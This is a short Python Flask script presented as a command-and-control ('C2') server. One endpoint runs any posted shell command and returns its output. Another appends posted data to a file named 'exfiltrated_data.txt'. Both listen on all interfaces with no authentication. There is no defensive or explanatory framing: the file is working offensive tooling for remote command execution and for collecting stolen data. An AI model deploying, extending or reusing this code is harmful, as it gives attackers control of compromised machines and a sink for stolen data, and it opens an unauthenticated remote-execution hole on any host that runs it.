from flask import Flask, request, jsonify
import subprocess
import os
import socket

app = Flask(__name__)

# C2 Server Configuration
C2_HOST = "0.0.0.0"  # Listen on all IPs
C2_PORT = 8080       # Port for HTTP

@app.route('/cmd', methods=['POST'])
def receive_command():
    command = request.json.get("command")
    if command:
        try:
            result = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
            return jsonify({"status": "success", "output": result.decode()})
        except Exception as e:
            return jsonify({"status": "error", "message": str(e)})
    return jsonify({"status": "error", "message": "No command provided"})

@app.route('/data', methods=['POST'])
def receive_data():
    data = request.json.get("data")
    if data:
        with open("exfiltrated_data.txt", "a") as f:
            f.write(data + "\n")
        return jsonify({"status": "success", "message": "Data received"})
    return jsonify({"status": "error", "message": "No data provided"})

if __name__ == "__main__":
    app.run(host=C2_HOST, port=C2_PORT)